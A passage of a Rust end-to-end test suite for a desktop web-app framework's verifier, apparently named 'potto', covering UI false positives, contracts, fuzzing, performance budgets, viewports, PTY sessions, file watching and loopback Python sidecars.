  <button id="dismiss-toast">Dismiss</button>
</div>
"#,
            "",
        ),
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(
        ok,
        "intentional overlay/badge triggered false positive: {verdict}"
    );
    assert_eq!(verdict["summary"]["blockers"], 0);
}

#[test]
fn e2e_23_true_negative_code_blocks_and_sql_null_no_placeholder_false_positive() {
    let app = TempApp::new("tn-code-null");
    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <h1>SQL & Code Viewer</h1>
  <pre><code>const x = NaN; // undefined [object Object]</code></pre>
  <textarea rows="2" cols="40">NaN undefined [object Object]</textarea>
  <table>
    <tr><td>id</td><td>deleted_at</td></tr>
    <tr><td>1</td><td>NULL</td></tr>
    <tr><td>2</td><td>null</td></tr>
  </table>
  <span data-potto-ignore-text>Intentional NaN example</span>
</main>
"#,
            "",
        ),
    );

    let (ok, verdict, _) = app.verify_json(&["--profile", "strict"]);
    assert!(
        ok,
        "code/SQL NULL triggered placeholder false positive: {verdict}"
    );
    assert_eq!(verdict["summary"]["blockers"], 0);
}

#[test]
fn e2e_24_true_negative_thin_2px_unfilled_canvas_passes_strict_canvas_non_blank() {
    let app = TempApp::new("tn-thin-canvas");
    app.write(
        "index.html",
        &base_html(
            r##"
<main>
  <h1>Thin Vector Chart</h1>
  <canvas id="chart" width="600" height="320" style="width:600px;height:320px;background:#0f172a;border:1px solid #334155;"></canvas>
</main>
<script type="module">
  const c = document.getElementById("chart");
  const ctx = c.getContext("2d");
  ctx.strokeStyle = "#38bdf8";
  ctx.lineWidth = 2;
  ctx.beginPath();
  ctx.moveTo(20, 290);
  ctx.lineTo(580, 30);
  ctx.stroke();
</script>
"##,
            "",
        ),
    );
    app.write(
        "potto.verify.toml",
        r#"
[[contract]]
name = "thin_line_canvas_detected_as_non_blank"
ensures = ["canvas_non_blank('#chart')"]
"#,
    );

    let (ok, verdict, _) = app.verify_json(&["--profile", "strict"]);
    assert!(
        ok,
        "thin 2px canvas line triggered false blank_canvas: {verdict}"
    );
    assert_eq!(verdict["summary"]["blockers"], 0);
}

#[test]
fn e2e_25_true_negative_async_click_auto_poll_zero_flake() {
    let app = TempApp::new("tn-async-poll");
    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <h1>Async State Update</h1>
  <button id="save">Save</button>
  <span id="msg">Idle</span>
</main>
<script type="module">
  document.getElementById("save").addEventListener("click", () => {
    setTimeout(() => {
      const m = document.getElementById("msg");
      m.textContent = "Saved";
      m.classList.add("saved-ok");
    }, 180);
  });
</script>
"#,
            "",
        ),
    );
    // Notice: NO manual `wait_ms`! Contract auto-polling must settle cleanly.
    app.write(
        "potto.verify.toml",
        r##"
[[contract]]
name = "async_save_settles_without_wait_ms"
requires = ["text('#msg') == 'Idle'"]
actions = [{ op = "click", target = "#save" }]
ensures = [
  "text('#msg') == 'Saved'",
  "has_class('#msg', 'saved-ok')",
]
"##,
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(ok, "async contract auto-polling failed: {verdict}");
    assert_eq!(verdict["summary"]["contracts_passed"], 1);
}

#[test]
fn e2e_26_true_negative_allow_rule_and_ignore_image_opt_out() {
    let app = TempApp::new("tn-allow-optout");
    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <h1>Allow & Opt-Out Test</h1>
  <span id="legacy-badge">Legacy NaN metric</span>
  <img id="opt-avatar" data-potto-ignore-image src="./optional-avatar.png" width="40" height="40" />
</main>
"#,
            "",
        ),
    );
    app.write(
        "potto.verify.toml",
        r#"
[[allow]]
rule = "ui.placeholder_leak"
selector = "*legacy-badge*"
reason = "Intentional legacy metric label"

[[allow]]
rule = "runtime.missing_local_resource"
reason = "Optional avatar may not exist locally"
"#,
    );

    let (ok, verdict, _) = app.verify_json(&["--wait-ms", "150"]);
    assert!(
        ok,
        "targeted allow + data-potto-ignore-image should pass: {verdict}"
    );
    assert_eq!(verdict["summary"]["blockers"], 0);
    assert!(
        verdict["summary"]["exempted"].as_u64().unwrap_or(0) >= 1,
        "expected >=1 exempted finding, verdict={verdict}"
    );
}

// ---------------------------------------------------------------------------
// E. Extended Fuzzing, Fonts, Perf Budgets, Full Actions, Diagnostics & Viewports
// ---------------------------------------------------------------------------

#[test]
fn e2e_27_fuzz_catches_hidden_tab_404_missing_resource() {
    let app = TempApp::new("fuzz-404");
    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <h1>Healthy Initial View</h1>
  <button id="load-broken">Load Report</button>
</main>
<script type="module">
  document.getElementById("load-broken").addEventListener("click", () => {
    fetch("./nonexistent-report.json").catch(() => {});
  });
</script>
"#,
            "",
        ),
    );

    // Without fuzzing, initial view passes
    let (ok_plain, v_plain, _) = app.verify_json(&[]);
    assert!(ok_plain, "plain verify should pass: {v_plain}");

    // With fuzzing, clicking #load-broken triggers 404 -> fuzz.missing_resource!
    let (ok_fuzz, v_fuzz, _) = app.verify_json(&["--fuzz", "6", "--seed", "7"]);
    assert!(!ok_fuzz, "fuzzing must catch hidden 404 resource: {v_fuzz}");
    assert!(
        has_blocker(&v_fuzz, "fuzz.missing_resource"),
        "blockers={:?}",
        blocker_rules(&v_fuzz)
    );
}

#[test]
fn e2e_28_ui_font_load_failure_caught() {
    let app = TempApp::new("font-fail");
    app.write(
        "index.html",
        &base_html(
            r#"
<main><h1 style="font-family:'GhostFont',sans-serif;">Missing Font Test</h1></main>
<script type="module">
  const face = new FontFace("GhostFont", "url(./missing-font.woff2)");
  document.fonts.add(face);
  face.load().catch(() => {});
</script>
"#,
            "",
        ),
    );

    let (ok, verdict, _) = app.verify_json(&["--profile", "strict", "--wait-ms", "200"]);
    assert!(!ok, "strict verify should catch missing font: {verdict}");
    let rules = blocker_rules(&verdict);
    assert!(
        rules
            .iter()
            .any(|r| r == "ui.font_load_failed" || r == "runtime.missing_local_resource"),
        "rules={rules:?}"
    );
}

#[test]
fn e2e_29_perf_budgets_enforce_max_dom_nodes() {
    let app = TempApp::new("perf-budget");
    app.write(
        "index.html",
        &base_html(
            r#"
<main id="list"></main>
<script type="module">
  const list = document.getElementById("list");
  for (let i = 0; i < 60; i++) {
    const p = document.createElement("p");
    p.textContent = "Row " + i;
    list.appendChild(p);
  }
</script>
"#,
            "",
        ),
    );
    app.write(
        "potto.verify.toml",
        r#"
[verify]
max_dom_nodes = 20
"#,
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(!ok, "expected perf.max_dom_nodes blocker: {verdict}");
    assert!(
        has_blocker(&verdict, "perf.dom_budget"),
        "blockers={:?}",
        blocker_rules(&verdict)
    );
    assert!(verdict["perf"]["dom_nodes"].as_u64().unwrap_or(0) >= 60);
}

#[test]
fn e2e_30_contract_type_fill_key_scroll_and_eval_js_actions() {
    let app = TempApp::new("actions-full");
    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <h1>Task Form</h1>
  <input id="task-input" type="text" placeholder="Task title" style="padding:6px;width:220px;" />
  <ul id="tasks"></ul>
  <div id="scroller" style="margin-top:12px;height:80px;overflow-y:auto;border:1px solid #334155;">
    <div style="height:400px;padding:8px;">Tall Scrollable Log</div>
  </div>
  <div id="scroll-pos">0</div>
</main>
<script type="module">
  const input = document.getElementById("task-input");
  const list = document.getElementById("tasks");
  input.addEventListener("keydown", (e) => {
    if (e.key === "Enter" && input.value.trim()) {
      const li = document.createElement("li");
      li.className = "task-item";
      li.textContent = input.value.trim();
      list.appendChild(li);
      input.value = "";
    }
  });
  const scroller = document.getElementById("scroller");
  scroller.addEventListener("scroll", () => {
    document.getElementById("scroll-pos").textContent = String(Math.round(scroller.scrollTop));
  });
</script>
"#,
            "",
        ),
    );
    app.write(
        "potto.verify.toml",
        r##"
[[contract]]
name = "form_type_enter_fill_scroll_and_eval"
requires = [
  "count('.task-item') == 0",
  "js(location.href.startsWith('potto://') || location.href.startsWith('https://potto.'))",
]
actions = [
  { op = "fill", target = "#task-input", value = "Buy milk" },
  { op = "assert", predicate = "value('#task-input') == 'Buy milk'" },
  { op = "key", target = "#task-input", key = "Enter" },
  { op = "type", target = "#task-input", text = "Ship v0.9" },
  { op = "key", target = "#task-input", key = "Enter" },
  { op = "scroll", target = "#scroller", dy = 120 },
  { op = "eval_js", code = "document.body.dataset.evalRan = 'yes';" },
]
ensures = [
  "count('.task-item') >= 2",
  "count('.task-item') <= 2",
  "text('#tasks') contains 'Buy milk'",
  "text('#tasks') contains 'Ship v0.9'",
  "attr('body', 'data-eval-ran') == 'yes'",
  "js(document.getElementById('scroller').scrollTop > 0)",
]
"##,
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(ok, "full actions contract failed: {verdict}");
    assert_eq!(verdict["summary"]["contracts_passed"], 1);
}

#[test]
fn e2e_31_contract_failure_diagnostics_report_exact_stage_and_actual_value() {
    let app = TempApp::new("contract-diag");
    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <h1>Diagnostics App</h1>
  <span id="counter">7</span>
  <button id="noop">No-Op</button>
</main>
"#,
            "",
        ),
    );
    app.write(
        "potto.verify.toml",
        r##"
[[contract]]
name = "fails_at_requires"
ensure_timeout_ms = 50
requires = ["text('#counter') == '99'"]
ensures = ["exists('#counter')"]

[[contract]]
name = "fails_at_action"
actions = [{ op = "click", target = "#does-not-exist" }]
ensures = ["exists('#counter')"]

[[contract]]
name = "fails_at_ensures"
ensure_timeout_ms = 60
actions = [{ op = "click", target = "#noop" }]
ensures = ["text('#counter') == '8'"]
"##,
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(!ok, "expected 3 failing contracts: {verdict}");
    let contracts = verdict["contracts"].as_array().unwrap();
    assert_eq!(contracts.len(), 3);
    assert_eq!(contracts[0]["stage"], "requires");
    assert_eq!(contracts[0]["requires"][0]["actual"], "7");
    assert_eq!(contracts[1]["stage"], "actions");
    assert!(contracts[1]["error"]
        .as_str()
        .unwrap_or("")
        .contains("does-not-exist"));
    assert_eq!(contracts[2]["stage"], "ensures");
    assert_eq!(contracts[2]["ensures"][0]["actual"], "7");
}

#[test]
fn e2e_32_multi_viewport_cli_override_reports_per_viewport_overflow_accurately() {
    let app = TempApp::new("multi-vp-cli");
    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <div style="width:700px;height:60px;background:#1e293b;border:1px solid #38bdf8;padding:12px;">
    Desktop-width 700px panel (fits 1280px, overflows 375px)
  </div>
</main>
"#,
            "",
        ),
    );

    let (ok, verdict, _) =
        app.verify_json(&["--profile", "strict", "--viewport", "1280x800,375x812"]);
    assert!(
        !ok,
        "expected 375x812 overflow blocker in strict: {verdict}"
    );
    let vps = verdict["viewports"].as_array().unwrap();
    assert_eq!(vps.len(), 2, "viewports={vps:?}");
    assert_eq!(vps[0]["viewport"], "1280x800");
    assert_eq!(vps[0]["viewport_overflow_x"], 0);
    assert_eq!(vps[0]["blockers"], 0);
    assert_eq!(vps[1]["viewport"], "375x812");
    assert!(vps[1]["viewport_overflow_x"].as_u64().unwrap_or(0) > 200);
    assert!(vps[1]["blockers"].as_u64().unwrap_or(0) >= 1);
}

// ---------------------------------------------------------------------------
// F. Native Backend Primitives: PTY, fs.watch, and Bundled Sidecars
// ---------------------------------------------------------------------------

#[test]
fn e2e_33_native_pty_interactive_shell_resize_and_permission_enforcement() {
    let app = TempApp::new("native-pty");
    app.write_manifest(
        r#"
[permissions]
pty = true
"#,
    );
    let shell_cmd = if cfg!(target_os = "windows") {
        "cmd.exe"
    } else {
        "sh"
    };
    app.write(
        "index.html",
        &base_html(
            &format!(
                r#"
<main>
  <h1>PTY Test</h1>
  <div id="status">booting</div>
  <pre id="out"></pre>
</main>
<script type="module">
  import {{ pty }} from "potto:sys";
  const statusEl = document.getElementById("status");
  const outEl = document.getElementById("out");
  let buf = "";
  let sessionId = null;

  pty.onData((ev) => {{
    if (ev.id !== sessionId) return;
    buf += ev.data;
    outEl.textContent = buf.slice(-400);
    if (buf.includes("POTTO_PTY_E2E_OK")) {{
      statusEl.textContent = "pty_ok";
    }}
  }});

  (async () => {{
    const s = await pty.spawn({{ program: "{shell_cmd}", cols: 80, rows: 24 }});
    sessionId = s.id;
    const resized = await pty.resize(s.id, 110, 32);
    if (resized.cols !== 110 || resized.rows !== 32) {{
      statusEl.textContent = "resize_fail";
      return;
    }}
    const active = await pty.list();
    if (!active.some((x) => x.id === s.id)) {{
      statusEl.textContent = "list_fail";
      return;
    }}
    await pty.write(s.id, "echo POTTO_PTY_E2E_OK\r\n");
  }})().catch((e) => {{
    statusEl.textContent = "err:" + (e.code || e.message);
  }});
</script>
"#
            ),
            "",
        ),
    );
    app.write(
        "potto.verify.toml",
        r##"
[[contract]]
name = "pty_spawns_resizes_and_streams_output"
ensure_timeout_ms = 8000
ensures = [
  "text('#status') == 'pty_ok'",
  "text('#out') contains 'POTTO_PTY_E2E_OK'",
]
"##,
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(ok, "PTY E2E failed: {verdict}");
    assert_eq!(verdict["summary"]["contracts_passed"], 1);
}

#[test]
fn e2e_34_native_fs_watch_detects_live_changes_and_unwatches() {
    let app = TempApp::new("native-fswatch");
    app.write_manifest(
        r#"
[permissions]
app_data = true
"#,
    );
    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <h1>FS Watch Test</h1>
  <div id="status">starting</div>
  <div id="seen"></div>
</main>
<script type="module">
  import { fs } from "potto:sys";
  const statusEl = document.getElementById("status");
  const seenEl = document.getElementById("seen");

  (async () => {
    await fs.writeText("$DATA/init.txt", "ready");
    const w = await fs.watch("$DATA", { recursive: true, debounceMs: 30 });
    const seen = new Set();
    const unsub = fs.onWatch((batch) => {
      if (batch.id !== w.id) return;
      for (const ev of batch.events) {
        if (ev.relPath) seen.add(ev.relPath);
      }
      seenEl.textContent = Array.from(seen).sort().join(",");
      if (seen.has("watched.txt")) {
        unsub();
        fs.unwatch(w.id).then(() => {
          statusEl.textContent = "watch_ok";
        });
      }
    });
    // Allow OS watcher stream to arm, then mutate file inside $DATA
    await new Promise((r) => setTimeout(r, 120));
    await fs.writeText("$DATA/watched.txt", "hello-watch");
  })().catch((e) => {
    statusEl.textContent = "err:" + (e.code || e.message);
  });
</script>
"#,
            "",
        ),
    );
    app.write(
        "potto.verify.toml",
        r##"
[[contract]]
name = "fs_watch_observes_mutation_and_unwatches"
ensure_timeout_ms = 5000
ensures = [
  "text('#status') == 'watch_ok'",
  "text('#seen') contains 'watched.txt'",
]
"##,
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(ok, "fs.watch E2E failed: {verdict}");
    assert_eq!(verdict["summary"]["contracts_passed"], 1);
}

#[cfg(unix)]
#[test]
fn e2e_35_sidecar_jsonl_rpc_and_http_loopback_with_macos_pack() {
    use std::os::unix::fs::PermissionsExt;

    let app = TempApp::new("sidecar-full");
    app.write_manifest(
        r#"
[permissions]
app_data = true

[sidecars.rpc]
path = "sidecars/rpc.py"
protocol = "jsonl"
restart = "on-failure"

[sidecars.api]
path = "sidecars/api.py"
protocol = "http"
health_path = "/health"
ready_timeout_ms = 5000
"#,
    );

    // 1. JSONL RPC + unsolicited push event sidecar
    app.write(
        "sidecars/rpc.py",
        r#"#!/usr/bin/env python3
import json, sys

print(json.dumps({"event": "ready", "sidecar": "rpc"}), flush=True)
for line in sys.stdin:
    line = line.strip()
    if not line:
        continue
    req = json.loads(line)
    req_id = req.get("id")
    method = req.get("method")
    params = req.get("params") or {}
    if method == "add":
        res = params.get("a", 0) + params.get("b", 0)
        print(json.dumps({"id": req_id, "result": {"sum": res}}), flush=True)
    else:
        print(json.dumps({"id": req_id, "error": {"code": "UNKNOWN", "message": "unknown"}}), flush=True)
"#,
    );

    // 2. Managed loopback HTTP sidecar verifying POTTO_SIDECAR_PORT & POTTO_SIDECAR_TOKEN
    app.write(
        "sidecars/api.py",
        r#"#!/usr/bin/env python3
import json, os
from http.server import BaseHTTPRequestHandler, HTTPServer

PORT = int(os.environ["POTTO_SIDECAR_PORT"])
TOKEN = os.environ["POTTO_SIDECAR_TOKEN"]

class Handler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        pass
    def do_GET(self):
        if self.path == "/health":
            body = json.dumps({"ok": True}).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        else:
            self.send_response(404)
            self.end_headers()
    def do_POST(self):
        if self.headers.get("X-Potto-Sidecar-Token") != TOKEN:
            self.send_response(401)
            self.end_headers()
            return
        length = int(self.headers.get("Content-Length", "0"))
        raw = self.rfile.read(length) if length else b"{}"
        data = json.loads(raw.decode() or "{}")
        body = json.dumps({"echo": data.get("msg"), "authed": True}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

HTTPServer(("127.0.0.1", PORT), Handler).serve_forever()
"#,
    );

    for rel in ["sidecars/rpc.py", "sidecars/api.py"] {
        let p = app.path().join(rel);
        let mut perms = fs::metadata(&p).unwrap().permissions();
        perms.set_mode(0o755);
        fs::set_permissions(&p, perms).unwrap();
    }

    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <h1>Sidecar Full Test</h1>
  <div id="rpc-out">pending</div>
  <div id="push-out">none</div>
  <div id="http-out">pending</div>
</main>
<script type="module">
  import { sidecar } from "potto:sys";
  const rpcEl = document.getElementById("rpc-out");
  const pushEl = document.getElementById("push-out");
  const httpEl = document.getElementById("http-out");

  sidecar.onMessage((ev) => {
    if (ev.name === "rpc" && ev.data && ev.data.event === "ready") {
      pushEl.textContent = "push_ready";
    }
  });

  (async () => {
    const rpcRes = await sidecar.call("rpc", "add", { a: 19, b: 23 });
    rpcEl.textContent = "sum:" + rpcRes.sum;

    const httpRes = await sidecar.fetch("api", "/echo", {
      method: "POST",
      body: { msg: "hello-sidecar" },
    });
    httpEl.textContent = httpRes.ok && httpRes.json.authed
      ? "http:" + httpRes.json.echo
      : "http_fail:" + httpRes.status;

    await sidecar.stop("rpc");
    await sidecar.stop("api");
  })().catch((e) => {
    rpcEl.textContent = "err:" + (e.code || e.message);
  });
</script>
"#,
            "",
        ),
    );
    app.write(
        "potto.verify.toml",
        r##"
[[contract]]
name = "sidecar_jsonl_rpc_push_and_http_fetch_work"
ensure_timeout_ms = 6000
ensures = [
  "text('#rpc-out') == 'sum:42'",
  "text('#push-out') == 'push_ready'",
  "text('#http-out') == 'http:hello-sidecar'",
]
"##,
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(ok, "sidecar E2E failed: {verdict}");
    assert_eq!(verdict["summary"]["contracts_passed"], 1);

    // Also verify macOS bundling + codesign + exclusion from app.pak
    #[cfg(target_os = "macos")]
    {
        let out = app.run_potto(&["pack", ".", "--target", "macos", "--verified", "--json"]);
        let stdout = String::from_utf8_lossy(&out.stdout);
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(
            out.status.success(),
            "macos pack failed:\nstdout={stdout}\nstderr={stderr}"
        );
        let pack_json: Value = serde_json::from_str(stdout.trim()).unwrap();
        assert_eq!(pack_json["sign_verified"], true, "pack={pack_json}");
        let packed = pack_json["sidecars_packed"].as_array().unwrap();
        assert_eq!(packed.len(), 2, "pack={pack_json}");
        let out_raw = PathBuf::from(pack_json["output"].as_str().unwrap());
        let bundle = if out_raw.is_absolute() {
            out_raw
        } else {
            app.path().join(out_raw)
        };
        assert!(
            bundle.join("Contents/MacOS/sidecars/rpc").is_file(),
            "missing rpc sidecar in {}",
            bundle.display()
        );
        assert!(
            bundle.join("Contents/MacOS/sidecars/api").is_file(),
            "missing api sidecar in {}",
            bundle.display()
        );
        // Sidecar binaries must live in Contents/MacOS/sidecars/, never duplicated inside app.pak
        let pak_bytes = fs::read(bundle.join("Contents/Resources/app.pak")).unwrap();
        assert!(!pak_bytes.windows(6).any(|w| w == b"rpc.py"));
        assert!(!pak_bytes.windows(6).any(|w| w == b"api.py"));
    }
}

#[test]
fn e2e_36_static_audit_catches_undeclared_pty_watch_and_sidecar() {
    let app = TempApp::new("undeclared-native");
    app.write(
        "index.html",
        &base_html(
            r#"
<main><h1>Undeclared Native APIs</h1></main>
<script type="module">
  import { pty, fs, sidecar } from "potto:sys";
  window.__run = async () => {
    await pty.spawn();
    await fs.watch("./data");
    await sidecar.call("ghost", "ping", {});
  };
</script>
"#,
            "",
        ),
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(!ok, "expected static permission blockers: {verdict}");
    let sels: Vec<&str> = verdict["blockers"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|b| b.get("selector").and_then(Value::as_str))
        .collect();
    assert!(sels.contains(&"potto.pty.spawn"), "sels={sels:?}");
    assert!(sels.contains(&"potto.fs.watch"), "sels={sels:?}");
    assert!(sels.contains(&"potto.sidecar.call(ghost)"), "sels={sels:?}");
}

#[cfg(unix)]
#[test]
fn e2e_37_sidecar_bundle_dir_auto_loopback_csp_and_macos_pack() {
    use std::os::unix::fs::PermissionsExt;

    let app = TempApp::new("sidecar-bundledir");
    app.write_manifest(
        r#"
[permissions]
app_data = true

[sidecars.srv]
bundle_dir = "sidecars/srv-rt"
path = "sidecars/srv-rt/bin/run.py"
protocol = "http"
health_path = "/health"
ready_timeout_ms = 5000
"#,
    );

    // Multi-file sidecar runtime: helper data file + executable entrypoint inside bundle_dir
    app.write("sidecars/srv-rt/lib/greeting.txt", "BUNDLE_DIR_OK");
    app.write(
        "sidecars/srv-rt/bin/run.py",
        r#"#!/usr/bin/env python3
import json, os
from pathlib import Path
from http.server import BaseHTTPRequestHandler, HTTPServer

PORT = int(os.environ["POTTO_SIDECAR_PORT"])
GREETING = (Path(__file__).resolve().parent.parent / "lib" / "greeting.txt").read_text().strip()

class Handler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        pass
    def do_GET(self):
        body = json.dumps({"ok": True, "greeting": GREETING}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

HTTPServer(("127.0.0.1", PORT), Handler).serve_forever()
"#,
    );
    let entry_p = app.path().join("sidecars/srv-rt/bin/run.py");
    let mut perms = fs::metadata(&entry_p).unwrap().permissions();
    perms.set_mode(0o755);
    fs::set_permissions(&entry_p, perms).unwrap();

    // Test DIRECT WebView browser `window.fetch(info.url + "/ping")` — succeeds ONLY because
    // potto automatically opens `http://127.0.0.1:*` & `ws://127.0.0.1:*` in CSP for HTTP sidecars!
    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <h1>Bundle Dir Sidecar</h1>
  <div id="direct-fetch">pending</div>
</main>
<script type="module">
  import { sidecar } from "potto:sys";
  const el = document.getElementById("direct-fetch");
  (async () => {
    const info = await sidecar.start("srv");
    const r = await fetch(info.url + "/ping");
    const data = await r.json();
    el.textContent = data.ok ? data.greeting : "bad";
    await sidecar.stop("srv");
  })().catch((e) => {
    el.textContent = "err:" + (e.code || e.message);
  });
</script>
"#,
            "",
        ),
    );
    app.write(
        "potto.verify.toml",
        r##"
[[contract]]
name = "bundle_dir_http_sidecar_allows_direct_loopback_fetch"
ensure_timeout_ms = 6000
ensures = [
  "text('#direct-fetch') == 'BUNDLE_DIR_OK'",
]
"##,
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(ok, "bundle_dir sidecar E2E failed: {verdict}");

    #[cfg(target_os = "macos")]
    {
        let out = app.run_potto(&["pack", ".", "--target", "macos", "--verified", "--json"]);
        let stdout = String::from_utf8_lossy(&out.stdout);
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(
            out.status.success(),
            "macos pack failed:\n{stdout}\n{stderr}"
        );
        let pack_json: Value = serde_json::from_str(stdout.trim()).unwrap();
        assert_eq!(pack_json["sign_verified"], true, "pack={pack_json}");
        let out_raw = PathBuf::from(pack_json["output"].as_str().unwrap());
        let bundle = if out_raw.is_absolute() {
            out_raw
        } else {
            app.path().join(out_raw)
        };
        assert!(bundle
            .join("Contents/Resources/sidecars/srv/bin/run.py")
            .is_file());
        assert!(bundle
            .join("Contents/Resources/sidecars/srv/lib/greeting.txt")
            .is_file());
        let pak_bytes = fs::read(bundle.join("Contents/Resources/app.pak")).unwrap();
        assert!(!pak_bytes.windows(12).any(|w| w == b"greeting.txt"));
    }
}

#[cfg(unix)]
#[test]
fn e2e_38_auto_start_slow_http_sidecar_waits_for_ready_before_returning_url() {
    use std::os::unix::fs::PermissionsExt;

    let app = TempApp::new("sidecar-autostart-race");
    app.write_manifest(
        r#"
[permissions]
app_data = true

[sidecars.slow]
path = "sidecars/slow.py"
protocol = "http"
auto_start = true
health_path = "/health"
ready_timeout_ms = 8000
"#,
    );

    // Intentionally sleep 650ms BEFORE binding TCP port to force the auto_start vs sidecar.start() race!
    app.write(
        "sidecars/slow.py",
        r#"#!/usr/bin/env python3
import json, os, time
from http.server import BaseHTTPRequestHandler, HTTPServer

time.sleep(0.65)
PORT = int(os.environ["POTTO_SIDECAR_PORT"])

class Handler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        pass
    def do_GET(self):
        if self.path == "/health":
            body = b'{"ok":true}'
            ct = "application/json"
        else:
            body = b'<!doctype html><html><body><h2 id="inner">SLOW_SIDECAR_READY</h2></body></html>'
            ct = "text/html; charset=utf-8"
        self.send_response(200)
        self.send_header("Content-Type", ct)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

HTTPServer(("127.0.0.1", PORT), Handler).serve_forever()
"#,
    );
    let p = app.path().join("sidecars/slow.py");
    let mut perms = fs::metadata(&p).unwrap().permissions();
    perms.set_mode(0o755);
    fs::set_permissions(&p, perms).unwrap();

    // Immediately call sidecar.start("slow") on page load and IMMEDIATELY bind <iframe src> + fetch()!
    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <h1>Auto-Start Race Guard</h1>
  <div id="fetch-state">pending</div>
  <div id="iframe-state">pending</div>
  <iframe id="f" style="width:400px;height:120px;border:1px solid #334155;"></iframe>
</main>
<script type="module">
  import { sidecar } from "potto:sys";
  const f = document.getElementById("f");
  const fetchEl = document.getElementById("fetch-state");
  const iframeEl = document.getElementById("iframe-state");
  f.addEventListener("load", () => {
    if (f.src && f.src.startsWith("http://127.0.0.1:")) {
      iframeEl.textContent = "iframe_loaded";
    }
  });
  (async () => {
    const info = await sidecar.start("slow");
    const r = await fetch(info.url + "/health");
    const j = await r.json();
    fetchEl.textContent = j.ok ? "fetch_ok" : "fetch_bad";
    f.src = info.url + "/";
  })().catch((e) => {
    fetchEl.textContent = "err:" + (e.code || e.message);
  });
</script>
"#,
            "",
        ),
    );
    app.write(
        "potto.verify.toml",
        r##"
[[contract]]
name = "auto_start_slow_http_sidecar_waits_for_readiness"
ensure_timeout_ms = 6000
ensures = [
  "text('#fetch-state') == 'fetch_ok'",
  "text('#iframe-state') == 'iframe_loaded'",
]
"##,
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(ok, "auto_start readiness race test failed: {verdict}");
    assert_eq!(verdict["summary"]["contracts_passed"], 1);
}
